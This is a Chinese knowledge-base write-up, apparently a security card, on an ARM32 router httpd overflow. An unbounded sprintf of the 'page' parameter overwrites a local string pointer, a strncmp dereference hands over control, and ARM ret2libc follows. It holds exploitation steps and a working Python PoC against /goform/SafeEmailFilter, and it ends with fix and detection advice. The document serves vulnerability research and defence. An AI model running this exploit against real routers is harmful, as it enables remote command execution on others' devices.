---
id: binary-pwn-stack-arm32-httpd-sprintf-local-string-pointer-overwrite-strncmp-ldrb-pc-control
title: 路由器 ARM32 httpd SafeEmailFilter：sprintf(page) 溢出覆盖相邻字符串指针，strncmp 的 ldrb 解引用受控指针导致 PC 控制并接 ARM ROP
type: scenario
domain: binary
path: binary/pwn/stack
technique: arm32-httpd-sprintf-adjacent-string-pointer-overwrite-strncmp-indirect-load
tags:
- pwn
- arm32
- router
- httpd
- stack-overflow
- pointer-overwrite
- strncmp
- rop
- iot
- firmware
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1024
  verified_at: '2026-12-10T03:53:22+08:00'
  notes: 已对照原文与关键截图核对：图53 源码 char s[256] + sprintf(s,firewall_email_list.asp?page=%s,v6) + strncmp(s1,add,3)；图55/57 strncmp+20 ldrb ip,[r3]，r3=0x61616a63（cjaa）；图58 cyclic -l cjaa=235；图59 0x64920 为打印 WeLoveLinux 的 sub_64920；图60 PC=zaa 首字符被隐去、SP=bbaa；图61 cyclic -l bbaa=103。已修正卡内 0x61616a61 笔误为 0x61616a63。235/103/99 偏移对应关系与 Thumb 首字符猜测保留原文不确定性（confidence medium）；未本机复现。dedup 除自匹配外 top 候选均为 Tenda AC15 同 gadget 不同触发点，related 不构成同链。
url: /docs/binary/pwn/stack/binary-pwn-stack-arm32-httpd-sprintf-local-string-pointer-overwrite-strncmp-ldrb-pc-control/
draft: false
kb_aliases:
- SafeEmailFilter 指针覆盖
- sprintf page 覆盖 s1 指针
- strncmp ldrb 间接寻址
- ARM Thumb 首字符猜测
- 路由器非 LR 覆盖 RCE
---

## 一句话结论

ARM32 路由器 httpd 的 `formSafeEmailFilter` 把 `page` 参数经 `sprintf(s, "firewall_email_list.asp?page=%s", page)` 写入 `char s[256]`（固定前缀 29 字节）；page 足够长时溢出只覆盖相邻局部变量（v5/v6/`s1` 等指针），不碰保存的 LR。之后 `strncmp(s1, "add", 3)` 使用被覆盖的 `s1` 指针，strncmp 内部 `ldrb ip, [r3]` 对攻击者字节（cyclic）解引用而崩溃/受控——把该处换成一个合法代码地址即可改变执行流，再按标准 ARM32 ret2libc（`pop {r3, pc}` + `mov r0, sp; blx r3`）调用 puts/system 完成命令执行。

## 原理

- **入口与溢出点**：`formSafeEmailFilter` 中 `char s[256]; v6 = sub_28C04(a1, "page", "1"); sprintf(s, "firewall_email_list.asp?page=%s", v6);`，`%s` 无宽度限制；前缀 `firewall_email_list.asp?page=` 为 29 字节，page 超过约 227 字节即越过 `s[256]`，进入相邻局部变量区（`v5/v6/s1` 等位于缓冲区之后）。
- **被覆盖的是局部指针而不是返回地址**：溢出长度较短（本例作者以约 235 字节的 cyclic 定位）时，保存的 LR/返回地址尚未被触及，崩溃发生在函数内部：`v1 = strncmp(s1, "add", 3)` 的 `s1` 已被 page 字节覆盖成 `0x61616a63`（'cjaa' 的 cyclic 片段），strncmp 在 `strncmp+20` 执行 `ldrb ip, [r3]`（r3=被覆盖的字符串指针）时解引用非法地址导致段错误。
- **PC 控制的形成**：ARM/Thumb 下该路径后续会把受控值装载进 PC（作者观察到 PC 被 cyclic 字符串填充、且首字符因 ARM/Thumb 切换被隐去），把覆盖值换成合法代码地址（作者用程序入口附近的 0x64920）即可让程序再次打印 `WeLoveLinux` 横幅，证明执行流被劫持；再用 `pwntools cyclic -l`/寄存器偏移定位到覆盖位置。
- **收尾 ROP**：劫持后沿用 ARM32 uClibc 的常规 ret2libc gadget：`pop {r3, pc}`（本例 libc+0x18298）把 system/puts 装入 r3，`mov r0, sp; blx r3`（libc+0x40cb8）以命令字符串为 r0 调用函数；libc 基址在 qemu-user 下通过 gdb `vmmap` 读取，payload 为 `'a'*offset + p32(pop_r3) + p32(func) + p32(mov_r0) + cmd`。
- **为什么成立**：程序只把溢出当作"缓冲区大小"问题，校验/长度限制只覆盖 `s[256]` 之外的返回地址场景；溢出先改写的是用于后续逻辑的局部指针，strncmp/字符串函数对指针的解引用成为新的控制点。ARM32 无 PIE/Canary、qemu 用户级无 ASLR，使地址固定、偏移可复用。
- **不确定点**：原文作者把该漏洞描述为"不属于栈溢出"，但源码可见 `sprintf` 写入固定 256 字节缓冲区，本质仍是栈溢出（只是首轮覆盖目标是局部指针而非 LR）；文中 235（cyclic 指针位置）、103（SP 旁 cyclic）与最终 99 偏移的对应关系以及 Thumb 首字符猜测需要按具体固件复核。本卡按源码与调试截图还原机制，confidence 标 medium。

## 触发条件

- ARM32 路由器 httpd（uClibc、无 PIE/Canary）暴露 `/goform/SafeEmailFilter`，`page` 参数进入 `sprintf` 固定缓冲区。
- 溢出可覆盖缓冲区后的局部指针变量（如 `s1`），且函数在返回前会通过该指针调用 strncmp 等字符串函数。
- 目标可仿真/调试（qemu-arm-static + gdb-multiarch），能确定 libc 基址与 gadget 偏移。
- 已知或可枚举 `pop {r3, pc}`、`mov r0, sp; blx r3` 一类 gadget。

## 利用步骤

1. 解包固件、qemu-arm-static chroot 启动 httpd（必要时 patch 启动检查），gdb-multiarch 连接。
2. 发送 `page=` + cyclic 串，观察崩溃寄存器：若 PC/ldrb 的指针值为 cyclic 片段，记录位置（本例 `cyclic -l cjaa` = 235）。
3. 用 `page='b'*N + p32(valid_code_addr)` 验证执行流：选程序入口/横幅打印地址，观察是否二次输出 `WeLoveLinux` 等标志；按 ARM/Thumb 切换调整地址最低位与首字符（作者从 99 开始猜）。
4. 定位 libc 基址（gdb `vmmap`），用 `pop {r3, pc}`、`mov r0, sp; blx r3` 构造 `func(cmd)` 链。
5. 先用 puts 验证（payload `'a'*offset + p32(pop_r3) + p32(puts) + p32(mov_r0) + cmd`），确认后替换为 system 执行命令。

## PoC

```python
import requests
from pwn import *

libc = ELF("./lib/libc.so.0")
base = 0xf6636000                      # gdb vmmap 读取的 libc 基址（qemu-user，示例）
puts = base + libc.sym['puts']
move_r0 = base + 0x00040cb8            # mov r0, sp; blx r3
r3_pop  = base + 0x00018298            # pop {r3, pc}
cmd = b"RCERCERCE\x00"

payload = {
    'op': b'add',
    'page': b'a'*99 + p32(r3_pop) + p32(puts) + p32(move_r0) + cmd
}
requests.post("http://192.168.100.166/goform/SafeEmailFilter", data=payload)
```

说明：偏移 99 为原文最终可用值（首轮 cyclic 定位为 235，作者另观察到 103 的 SP 值并按 Thumb 首字符猜测调整）；不同固件需重新定位。未在本机复现。

## 变体与关联

- ARM32 路由器栈溢出（覆盖 LR）的常规 ret2libc 流程见 Tenda AC15 系列卡，如 [[binary-pwn-stack-tenda-ac15-setcfm-funcpara1-sprintf-arm-rop]]（同款 `pop {r3,pc}`/`mov r0,sp; blx r3` gadget 与 qemu 仿真流程）；本卡的增量是**先覆盖局部字符串指针、在返回前由 strncmp 触发**。
- 同类"溢出改相邻局部变量/函数指针"思路见 [[binary-pwn-stack-adjacent-function-pointer-overwrite-ret2win]]、[[binary-pwn-stack-adjacent-local-variable-overwrite-check-bypass]]；本卡的控制点在 libc 字符串函数对指针的解引用。
- 变体：被覆盖指针若用于 strlen/memcpy/sprintf 等可得到任意读/写；若用于函数指针表则可直接调用。
- 边界：无溢出（page 被长度限制）、编译器安排指针在缓冲区之前、strncmp 内联化不读内存、或开启 PIE/ASLR/Canary 时需换路径。

## 检测与防御

- **修复**：用 `snprintf(s, sizeof(s), ...)`；对 page 做长度与字符白名单校验；不要用 `sprintf` 拼接用户参数。
- **代码审计**：搜索固定缓冲区 + `sprintf("%s")`；关注缓冲区后紧邻的指针变量（尤其会被 strncmp/strlen 使用的），它们比返回地址更容易被短溢出击中。
- **加固**：开启 PIE/ASLR/Canary/RELRO；qemu 调试仅限本地；对 httpd 崩溃做 core 分析，ldrb/strncmp 解引用异常地址是典型信号。
- **检测**：请求 page 参数超长/含 cyclic 模式；进程在 strncmp/strlen 内部以非映射地址崩溃；同一接口高频异常请求。
